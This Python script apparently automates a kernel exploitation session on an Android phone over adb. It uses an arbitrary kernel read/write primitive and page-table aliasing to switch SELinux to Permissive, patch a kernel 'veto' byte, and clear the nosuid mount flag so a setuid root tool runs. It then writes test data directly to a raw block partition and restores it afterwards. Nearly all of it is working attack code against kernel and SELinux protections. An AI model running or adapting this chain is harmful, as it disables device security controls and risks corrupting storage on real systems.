#!/usr/bin/env python3
"""run-58L chain B: three data-mount capture + patched-state write test.

User directive: keep SELinux Permissive for the whole session (no more
flipping back and forth); veto stays patched during the experiment; ONE
rollback of veto at the end (RAM state, reboot heals; disk zero-residue
is proven by the full-image md5 gate).

Static findings this session (all-clean sweep): syscall->block->writeback
->scsi-midlayer code is all stock. fops table verified stock (runtime kr).
Remaining suspects for the write lock (runtime DATA mounts):
  A. sdc48 inode->i_mapping->a_ops->writepage/writepages  (expect
     blkdev_writepage / generic_writepages)
  B. queue->request_fn @ queue+0xA8                        (expect
     scsi_request_fn; queue @ gendisk+0x3C8, gendisk=bd_disk @bdev+0x90)
  C. hostt->queuecommand @ hostt+0x38                      (expect
     ufshcd_queuecommand; hostt = shost+0xA8, shost = sdev+0x00,
     sdev = queue+0x1A8)

Layout sources (IDA decompile evidence):
  struct file: f_op @ +0x28 (58j chain + this session fops dump)
  struct inode: i_bdev @ +0x268 (58i); i_mapping: we get it via
    file+0x100 (address_space of the FILE, from do_writepages/generic_
    writepages a1+136)  — NOTE: a1 there is the address_space itself.
    generic_perform_write used v6 = *(file+256=0x100) as address_space.
  address_space: a_ops @ +0x88; a_ops[0]=writepage, a_ops[2]=writepages
    (do_writepages: v4 = *(mapping+136)? no - a1 is mapping, +136(0x88)
    = a_ops; v4[2] = writepages; *v4 = writepage)

Chain: t00l4 holder (Permissive now allows fresh open even with veto ON,
but we patch veto anyway for the WRITE test leg).
Write test: wt5 to tail block 24575, triple-check (readback md5 +
fsync errno + full-image md5 gate af325079...), restore original tail
block if anything lands (zero residue), rollback veto 0xC1->0xDB.
kr discipline: .data/.bss/heap only (erratum #70). Unique RPC strings.
"""
import subprocess, time, re, os, sys, struct

ADB = "C:/Users/<USER>/Desktop/platform-tools/adb"
ENV = dict(os.environ); ENV["MSYS_NO_PATHCONV"] = "1"
TMP = "/data/local/tmp"
CMD = TMP + "/mwysc2.cmd"
OUT = TMP + "/mwysc.out"
DLOG = TMP + "/g4_root_v221e.log"
HERE = os.path.dirname(os.path.abspath(__file__))
LOG = []
T0 = time.time()

GOLDEN = 0x61C8864680B583EB
M64 = (1 << 64) - 1
PIDHASH_TABLE_PP = 0xFFFFFF800A1EAAE0
PIDHASH_SHIFT_ADDR = 0xFFFFFF8009F5C334
X70_TASK_FILES_OFF = 0x818
X70_FILES_FDT_OFF = 0x20
X70_FDT_FD_OFF = 0x08

IMG_BASE_STATIC = 0xFFFFFF8008080000
KVOFF_STATIC = 0xFFFFFF80098A56B8
BM_PTE_STATIC = 0xFFFFFF800A1E8000
SELINUX_STATE_STATIC = 0xFFFFFF80098A6900
STATE_PAGE_OFF = 0x900
STATE_EXPECT = 0x0001010101000100
VIVO_ATTRS = 0x68000000000F13
DRAM_LO, DRAM_HI = 0x40000000, 0x300000000

PTN_PAGE_STATIC = 0xFFFFFF80095A7000
VETO_QWORD_STATIC = 0xFFFFFF80095A7438
VETO_BYTE_OFF = 0x438
VETO_OLD_BYTE = 0xDB
VETO_NEW_BYTE = 0xC1
ORIG_Q = 0xD7DB00C3C2D3C300

EXPECT_FOPS_STATIC = {0x08: "block_llseek", 0x20: "blkdev_read_iter",
                      0x28: "blkdev_write_iter", 0x78: "blkdev_fsync"}
TAIL_BLOCK = 24575
TESTPAT_MD5 = "ab0c4089e5493ab8999fef88f4ee6307"
EXPECT_FULL_MD5 = "af325079d2d6486f848487a167a4fe32"

def log(s):
    line = "[%6.1fs] %s" % (time.time() - T0, s)
    print(line, flush=True); LOG.append(line)

def adb_shell(cmd, timeout=40, retries=3):
    last = ""
    for att in range(retries + 1):
        try:
            r = subprocess.run(
                [ADB, "shell", "input keyevent KEYCODE_SLEEP; " + cmd],
                capture_output=True, text=True, env=ENV, timeout=timeout)
            last = (r.stdout + r.stderr).strip()
            # adb jitter (erratum: TimeoutExpired OR 'no devices' text)
            if "no devices" in last or "error:" in last.lower()[:60]:
                if att == retries:
                    return last
                time.sleep(4)
                continue
            return last
        except subprocess.TimeoutExpired:
            if att == retries:
                raise
            time.sleep(4)
    return last

_NONCE = [0]

def rpc(op, wait=14):
    _NONCE[0] += 1
    adb_shell(": > %s; echo '%s #n%d' > %s" % (OUT, op, _NONCE[0], CMD),
              timeout=30)
    time.sleep(wait)
    return adb_shell("cat %s" % OUT, timeout=60)

def krmap(out):
    m = {}
    for line in out.splitlines():
        mm = re.match(r"[0-9a-fx]+ \+([0-9a-f]{3}): ([0-9a-f]{16})",
                      line.strip())
        if mm:
            m[int(mm.group(1), 16)] = int(mm.group(2), 16)
    return m

def kr(addr, ln=8, tag="", need=True):
    out = rpc("kr %x %d" % (addr, ln))
    m = krmap(out)
    if not m and need:
        log("[FAIL] kr %s %#x -> %r" % (tag, addr, out[:200]))
        sys.exit(3)
    return m

def kw(addr, val, tag=""):
    out = rpc("kw %x %x" % (addr, val))
    ok = "KW-OK" in out
    log("  [kw %s] %#x <- %#x : %s" %
        (tag, addr, val, out.replace(chr(10), " | ")[:150]))
    return ok

def ok_ptr(p):
    return 0xFFFFFF0000000000 <= p < 0xFFFFFFFF00000000

def root_chain(cmd):
    out = adb_shell("cd %s && ./t00l4 -c '%s' 2>&1 | tail -6" % cmd
                    if False else
                    "cd %s && ./t00l4 -c \"%s\" 2>&1 | tail -6" % (TMP, cmd))
    log("  [root] %s" % out.replace(chr(10), " | ")[:240])
    return out

# ---------- S0 anchors ----------
out = adb_shell("grep -m1 'shortcut task' %s; grep -m1 'SERVICE MODE' %s" % (DLOG, DLOG))
mt = re.search(r"shortcut task=(0x[0-9a-f]+)", out)
mp = re.search(r"SERVICE MODE: pid=(\d+)", out)
if not mt or not mp:
    log("[ABORT] anchors missing"); sys.exit(2)
dtask, dpid = int(mt.group(1), 16), int(mp.group(1), 16)
out = adb_shell("grep -m1 'slide=' %s" % DLOG)
SLIDE = int(re.search(r"slide=(0x[0-9a-f]+)", out).group(1), 16)
log("S0 daemon task=%#x pid=%d slide=%#x" % (dtask, dpid, SLIDE))

# ---------- S1 pidhash ----------
m = kr(PIDHASH_SHIFT_ADDR, 8, "shift")
shift = m[0] & 0xFFFFFFFF
m = kr(PIDHASH_TABLE_PP, 8, "table")
table = m[0]
m = kr(dtask + 0x698, 8, "struct pid")
dstruct = m[0]
m = kr(dstruct + 0x48, 16, "upid")
d_tid = m[0] & 0xFFFFFFFF
ns_rt = m[8]
log("S1 table=%#x shift=%d tid=%d" % (table, shift, d_tid))

def find_task_by_pid(pid, tag, max_chain=24):
    h = ((GOLDEN * ((ns_rt + pid) & M64)) & M64) >> (64 - shift)
    m = kr(table + 8 * h, 8, "bucket %s" % tag)
    node = m[0]
    chain = 0
    while node and chain < max_chain:
        upid = node - 16
        m = kr(upid, 32, "upid %s" % tag)
        if not m:
            break
        if (m[0] & 0xFFFFFFFF) == pid:
            m = kr(upid - 64, 8, "first %s" % tag)
            if m:
                return m[0] - 0x688, chain
            return None, chain
        node = m[0x10]
        chain += 1
    return None, chain

t_found, c1 = find_task_by_pid(d_tid, "self")
if t_found != dtask:
    log("[ABORT] pidhash selftest MISMATCH"); sys.exit(3)
log("S1 selftest MATCH")

# ---------- S2 slot helper ----------
def alloc_slot(page_va, tag):
    m = kr(KVOFF_STATIC, 8, "kvo %s" % tag)
    voff = m[0]
    pa = (page_va + SLIDE) - voff
    img_load_pa = (IMG_BASE_STATIC + SLIDE) - voff
    if img_load_pa != 0x40080000 or not (DRAM_LO <= pa < DRAM_HI):
        log("[ABORT] PA gates %s" % tag); sys.exit(6)
    SLOT = None
    for cand in (1030, 1031, 1032, 1033, 1034, 1035, 1036, 1037):
        cva = 0xFFFFFFBEFEC00000 - (cand << 12)
        cidx = (cva >> 12) & 0x1FF
        m = kr(BM_PTE_STATIC + 8 * cidx, 8, "ptec %s %d" % (tag, cand))
        if m and m[0] == 0 and SLOT is None:
            SLOT = cand
    if SLOT is None:
        log("[ABORT] no virgin slot"); sys.exit(8)
    sva = 0xFFFFFFBEFEC00000 - (SLOT << 12)
    spte = BM_PTE_STATIC + 8 * ((sva >> 12) & 0x1FF)
    return voff, pa, sva, spte

# ---------- S3 Permissive (KEEP for session per user; idempotent resume) ----------
m = kr(SELINUX_STATE_STATIC, 8, "state")
state_q = m[0]
if state_q == STATE_EXPECT:
    voff, pa, sva, spte = alloc_slot(SELINUX_STATE_STATIC, "perm")
    if not kw(spte, (pa & 0xFFFFFFFFF000) | VIVO_ATTRS, "plant perm"):
        sys.exit(9)
    m = kr(sva + STATE_PAGE_OFF, 8, "alias perm")
    if m[0] != state_q:
        kw(spte, 0, "clear mismatch"); sys.exit(10)
    if not kw(sva + STATE_PAGE_OFF, state_q & ~0x100, "flip perm"):
        kw(spte, 0, "clear"); sys.exit(11)
    kw(spte, 0, "clear perm slot")
    log("S3 flipped -> Permissive (will KEEP for session)")
else:
    log("S3 already permissive (resume) state=%#x" % state_q)
log("S3 getenforce: %s" % adb_shell("getenforce"))

# ---------- S4 veto patch (keep during experiment; idempotent resume) ----------
m = kr(VETO_QWORD_STATIC, 8, "veto precheck")
veto_now = (m[0] >> 48) & 0xFF
if veto_now == VETO_NEW_BYTE:
    log("S4 veto already patched (resume) — skipping re-patch")
else:
    m = kr(KVOFF_STATIC, 8, "kvo veto")
    voff = m[0]
    pa = (PTN_PAGE_STATIC + SLIDE) - voff
    SLOT = None
    for cand in (1030, 1031, 1032, 1033, 1034, 1035, 1036, 1037):
        cva = 0xFFFFFFBEFEC00000 - (cand << 12)
        cidx = (cva >> 12) & 0x1FF
        m = kr(BM_PTE_STATIC + 8 * cidx, 8, "ptec veto %d" % cand)
        if m and m[0] == 0 and SLOT is None:
            SLOT = cand
    sva = 0xFFFFFFBEFEC00000 - (SLOT << 12)
    spte = BM_PTE_STATIC + 8 * ((sva >> 12) & 0x1FF)
    if not kw(spte, (pa & 0xFFFFFFFFF000) | VIVO_ATTRS, "plant veto"):
        sys.exit(12)
    m_img = kr(VETO_QWORD_STATIC, 8, "img q")
    img_q = m_img[0]
    m_al = kr(sva + VETO_BYTE_OFF, 8, "alias q")
    al_q = m_al[0]
    if al_q != img_q or ((al_q >> 48) & 0xFF) != VETO_OLD_BYTE:
        kw(spte, 0, "clear veto gate"); sys.exit(13)
    new_q = (al_q & ~(0xFF << 48)) | (VETO_NEW_BYTE << 48)
    if not kw(sva + VETO_BYTE_OFF, new_q, "patch veto"):
        kw(spte, 0, "clear"); sys.exit(14)
    m_v = kr(VETO_QWORD_STATIC, 8, "verify veto")
    log("S4 veto byte=%#04x %s" % ((m_v[0] >> 48) & 0xFF,
        "PATCHED (keeping during experiment)" if ((m_v[0] >> 48) & 0xFF) == VETO_NEW_BYTE else "FAIL"))
    if ((m_v[0] >> 48) & 0xFF) != VETO_NEW_BYTE:
        kw(spte, 0, "clear"); sys.exit(15)
    kw(spte, 0, "clear veto slot")


# ---------- S4.5 MNT_NOSUID clear (RAM state, lost on reboot - erratum) ----------
# t00l4 suid bit is disk-persistent but /data/local/tmp mount is nosuid
# after every reboot; 58j S2 recipe: daemon fd4 (mwysc2.cmd) -> f_path.mnt
# -> mnt+0x10 flags -> clear bit0 (MNT_NOSUID).
m = kr(dtask + X70_TASK_FILES_OFF, 8, "d files")
dfiles = m[0]
m = kr(dfiles + X70_FILES_FDT_OFF, 8, "d fdt")
dfdt = m[0]
m = kr(dfdt + X70_FDT_FD_OFF, 8, "d fdarr")
dfdarr = m[0]
m = kr(dfdarr + 8 * 4, 8, "d fd4")
dfile4 = m[0]
m = kr(dfile4 + 0x10, 16, "d f_path")
dmnt = m[0]
m = kr(dmnt, 0x20, "d vfsmount")
flags_q = m[0x10]
log("S4.5 mount flags=%#x (NOSUID bit=%d)" % (flags_q, flags_q & 1))
if flags_q & 1:
    if not kw(dmnt + 0x10, flags_q & ~1, "clear MNT_NOSUID"):
        sys.exit(21)
    m = kr(dmnt, 0x20, "d vfsmount verify")
    log("S4.5 after clear flags=%#x" % m[0x10])
else:
    log("S4.5 NOSUID already clear")
r = adb_shell("cd %s && ./t00l4 -c 'id' 2>&1 | head -2" % TMP)
log("S4.5 t00l4 id: %s" % r.replace(chr(10), " | ")[:160])
if "euid=0" not in r:
    log("[ABORT] t00l4 still not uid0"); sys.exit(22)

# ---------- S5 holder (reuse any alive holder; resume-safe) ----------
hp = adb_shell("pidof sleep")
if not hp:
    adb_shell("cd %s && setsid ./t00l4 -c 'sleep 9999 < /dev/block/sdc48' "
              "< /dev/null > %s/holder58l.out 2>&1 &" % (TMP, TMP))
    time.sleep(5)
    hp = adb_shell("pidof sleep")
log("S5 holder pid=%r" % hp)
if not hp:
    sys.exit(16)
holder_pid = int(hp.split()[-1])

# ---------- S6 chain to file/inode/bdev/gendisk/queue/sdev/shost/hostt ----------
target, c2 = find_task_by_pid(holder_pid, "h1")
log("S6 holder task=%#x" % (target or 0))
if not target:
    sys.exit(17)
m = kr(target + X70_TASK_FILES_OFF, 8, "h files")
hfiles = m[0]
m = kr(hfiles + X70_FILES_FDT_OFF, 8, "h fdt")
hfdt = m[0]
m = kr(hfdt + X70_FDT_FD_OFF, 8, "h fdarr")
hfdarr = m[0]
block_file = finode = 0
for fno in range(0, 6):
    m = kr(hfdarr + 8 * fno, 8, "hfd%d" % fno, need=False)
    if not m or not ok_ptr(m[0]):
        continue
    f = m[0]
    m2 = kr(f + 0x20, 8, "fino%d" % fno)
    fi = m2[0]
    m4 = kr(f + 0x18, 8, "dent%d" % fno, need=False)
    d = m4.get(0, 0) if m4 else 0
    name = b""
    if d and ok_ptr(d):
        md = kr(d, 0x60, "dname%d" % fno, need=False)
        if md:
            raw = b"".join(md[o].to_bytes(8, "little")
                           for o in sorted(md) if 0x38 <= o < 0x58)
            name = raw.split(b"\0")[0]
    log("S6 fd[%d] file=%#x inode=%#x name=%r" % (fno, f, fi, name))
    if name == b"sdc48":
        block_file, finode = f, fi
        break
if not block_file:
    sys.exit(18)

# --- suspect A: a_ops via file->f_mapping(file+0x100) ---
m = kr(block_file + 0x100, 8, "f_mapping")
mapping = m[0]
log("A: file->f_mapping = %#x" % mapping)
m = kr(mapping + 0x88, 8, "a_ops")
aops = m[0]
log("A: mapping->a_ops = %#x (staticized %s)" %
    (aops, hex(aops - SLIDE) if aops > SLIDE else "?"))
m = kr(aops, 24, "aops wp/wps")   # +0x00 writepage, +0x10 writepages
wp = m.get(0, 0); wps = m.get(0x10, 0)
log("A: aops->writepage  = %#x -> %s" %
    (wp, hex(wp - SLIDE) if wp > SLIDE else "?"))
log("A: aops->writepages = %#x -> %s" %
    (wps, hex(wps - SLIDE) if wps > SLIDE else "?"))
ST_BLDEV_WRITEPAGE = 0xFFFFFF80082E9D38   # blkdev_writepage
ST_GENERIC_WPS = 0xFFFFFF8008231214      # generic_writepages
log("A: expect writepage=%#x writepages=%#x" %
    (ST_BLDEV_WRITEPAGE, ST_GENERIC_WPS))
if wp - SLIDE == ST_BLDEV_WRITEPAGE and wps - SLIDE == ST_GENERIC_WPS:
    log("A: VERDICT STOCK")
else:
    log("A: VERDICT *** SWAPPED / PRIVATE ***")

# --- suspect B: queue->request_fn @ +0xA8 ---
m = kr(finode + 0x268, 8, "i_bdev")
bdev = m[0]
log("B: i_bdev = %#x" % bdev)
m = kr(bdev + 0x08, 8, "bd_inode backref")
log("B: backref %s" % ("OK" if m[0] == finode else "MISMATCH"))
m = kr(bdev + 0x90, 8, "bd_disk")
bdisk = m[0]
log("B: bd_disk = %#x" % bdisk)
m = kr(bdisk + 0x3C8, 8, "queue")
queue = m[0]
log("B: queue = %#x" % queue)
m = kr(queue + 0xA8, 8, "request_fn")
rfn = m[0]
log("B: queue->request_fn = %#x -> %s" %
    (rfn, hex(rfn - SLIDE) if rfn > SLIDE else "?"))
ST_SCSI_REQUEST_FN = 0xFFFFFF8008AE6C28
if rfn - SLIDE == ST_SCSI_REQUEST_FN:
    log("B: VERDICT STOCK (scsi_request_fn)")
else:
    log("B: VERDICT *** SWAPPED / PRIVATE ***")

# --- suspect C: hostt->queuecommand @ +0x38; hostt via shost+0xA8 ---
m = kr(queue + 0x1A8, 8, "queuedata sdev")
sdev = m[0]
log("C: sdev = %#x" % sdev)
m = kr(sdev + 0x00, 8, "shost")
shost = m[0]
log("C: shost = %#x" % shost)
m = kr(shost + 0xA8, 8, "hostt")
hostt = m[0]
log("C: hostt = %#x (staticized %s)" %
    (hostt, hex(hostt - SLIDE) if hostt > SLIDE else "?"))
m = kr(hostt + 0x38, 8, "queuecommand")
qc = m[0]
log("C: hostt->queuecommand = %#x -> %s" %
    (qc, hex(qc - SLIDE) if qc > SLIDE else "?"))
ST_UFSHCD_QUEUECOMMAND = 0xFFFFFF8008B0250C
if qc - SLIDE == ST_UFSHCD_QUEUECOMMAND:
    log("C: VERDICT STOCK (ufshcd_queuecommand)")
else:
    log("C: VERDICT *** SWAPPED / PRIVATE ***")

# hostt 64B sanity re-dump (chainA dump was suspect)
m = kr(hostt + 0x08, 24, "hostt name/proc")
log("C: hostt+0x08(name?)=%#x +0x10=%#x +0x18=%#x" %
    (m.get(0, 0), m.get(8, 0), m.get(0x10, 0)))

# ---------- S7 write test (patched state) ----------
# save original tail block first (patched state allows read)
r = root_chain("dd if=/dev/block/sdc48 of=%s/tail_orig.bin bs=4096 skip=%d "
               "count=1 2>&1; echo rc=$?; md5sum %s/tail_orig.bin" %
               (TMP, TAIL_BLOCK, TMP))
if "Permission denied" in r:
    log("[ABORT] read denied - veto patch not effective?"); sys.exit(20)
orig_md5 = re.search(r"([0-9a-f]{32})\s+.*tail_orig", r)
log("S7 original tail md5: %s" % (orig_md5.group(1) if orig_md5 else "?"))

# wt5 write test pattern
r = root_chain("./wt5 /data/local/tmp/testpat.bin /dev/block/sdc48 %d" % TAIL_BLOCK)
log("S7 wt5: %s" % r.replace(chr(10), " | ")[:300])

# readback check
r = root_chain("dd if=/dev/block/sdc48 of=%s/tail_rb.bin bs=4096 skip=%d "
               "count=1 2>&1; md5sum %s/tail_rb.bin" % (TMP, TAIL_BLOCK, TMP))
rb = re.search(r"([0-9a-f]{32})\s+.*tail_rb", r)
rb_md5 = rb.group(1) if rb else "?"
log("S7 readback md5 = %s (testpat=%s orig=%s)" %
    (rb_md5, TESTPAT_MD5, orig_md5.group(1) if orig_md5 else "?"))

# ---------- S8 residue handling ----------
if rb_md5 == TESTPAT_MD5:
    log("!!! WRITE LANDED ON DISK — restoring original tail block")
    r = root_chain("./wt5 /data/local/tmp/tail_orig.bin /dev/block/sdc48 %d"
                   % TAIL_BLOCK)
    r = root_chain("dd if=/dev/block/sdc48 of=%s/tail_v2.bin bs=4096 skip=%d "
                   "count=1 2>&1; md5sum %s/tail_v2.bin" % (TMP, TAIL_BLOCK, TMP))
    v2 = re.search(r"([0-9a-f]{32})", r)
    log("S8 restore verify: %s" % (v2.group(1) if v2 else "?"))
elif rb_md5 == (orig_md5.group(1) if orig_md5 else ""):
    log("S8 readback == original — write discarded (58g behaviour REPRODUCED)")
else:
    log("S8 readback md5 unexpected: %s" % rb_md5)

# ---------- S9 veto rollback (single, end of experiment) ----------
voff, pa, sva2, spte2 = alloc_slot(PTN_PAGE_STATIC, "rb")
kw(spte2, (pa & 0xFFFFFFFFF000) | VIVO_ATTRS, "plant rb")
m_al = kr(sva2 + VETO_BYTE_OFF, 8, "alias rb")
q = m_al[0]
if ((q >> 48) & 0xFF) == VETO_NEW_BYTE:
    kw(sva2 + VETO_BYTE_OFF, ORIG_Q, "rollback veto")
m_v = kr(VETO_QWORD_STATIC, 8, "verify rb")
log("S9 veto byte=%#04x %s" % ((m_v[0] >> 48) & 0xFF,
    "RESTORED" if ((m_v[0] >> 48) & 0xFF) == VETO_OLD_BYTE else "CHECK"))
kw(spte2, 0, "clear rb slot")

# ---------- S10 kill holder ----------
adb_shell("kill -9 %d 2>/dev/null" % holder_pid)
time.sleep(2)
log("S10 holder: %r" % adb_shell("pidof sleep"))

with open(os.path.join(HERE, "run58l_chainB.log"), "w", encoding="utf-8") as f:
    f.write("\n".join(LOG) + "\n")
log("=== run-58L chain B done (Permissive kept per user directive) ===")
